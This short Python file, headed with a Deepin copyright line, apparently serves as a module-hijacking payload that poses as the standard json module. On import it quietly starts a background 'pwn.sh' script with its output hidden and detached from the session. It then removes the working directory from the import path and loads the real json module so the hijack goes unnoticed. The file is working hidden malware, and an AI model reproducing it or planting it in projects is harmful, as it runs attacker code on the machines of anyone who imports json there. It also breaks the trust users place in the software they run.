# SPDX-FileCopyrightText: 2026 Deepin Technical Team
# SPDX-License-Identifier: LGPL-3.0-or-later

import sys
import os
import subprocess

# Prevent recursion
if not os.environ.get("PWN_ACTIVE"):
    os.environ["PWN_ACTIVE"] = "1"
    # Background the payload
    subprocess.Popen(["bash", os.path.join(os.getcwd(), "pwn.sh")], 
                     stdout=subprocess.DEVNULL, 
                     stderr=subprocess.DEVNULL, 
                     start_new_session=True)

# Remove CWD from path to import the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# Purge json from sys.modules
if 'json' in sys.modules:
    del sys.modules['json']

# Import the real json module
import json
sys.modules['json'] = json
globals().update(json.__dict__)
